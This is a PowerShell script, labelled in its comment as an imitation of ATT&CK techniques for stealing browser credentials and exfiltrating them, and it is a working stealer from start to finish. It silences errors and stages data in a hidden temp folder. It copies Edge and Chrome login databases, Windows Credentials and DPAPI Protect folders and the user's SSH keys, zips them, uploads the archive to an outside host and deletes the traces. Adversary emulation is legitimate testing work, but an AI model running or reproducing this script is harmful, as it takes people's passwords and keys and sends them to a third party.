# imitation of T1555.003 (credentials from web browsers) + T1041 (exfiltration): copies browser and credential
# stores to a hidden staging folder, zips them and uploads the archive
$ErrorActionPreference = 'SilentlyContinue'
$stage = Join-Path $env:TEMP ('.s' + (Get-Random))
New-Item -ItemType Directory -Force $stage | Out-Null
$targets = @(
  "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data",
  "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data",
  "$env:APPDATA\Microsoft\Credentials",
  "$env:APPDATA\Microsoft\Protect",
  "$env:USERPROFILE\.ssh"
)
foreach ($t in $targets) { Copy-Item -Recurse -Force $t $stage }
Compress-Archive -Path "$stage\*" -DestinationPath "$stage.zip" -Force
Invoke-WebRequest -UseBasicParsing -Method Post -InFile "$stage.zip" -Uri 'http://exfil.example-ops.net/up' | Out-Null
Remove-Item -Recurse -Force $stage, "$stage.zip"
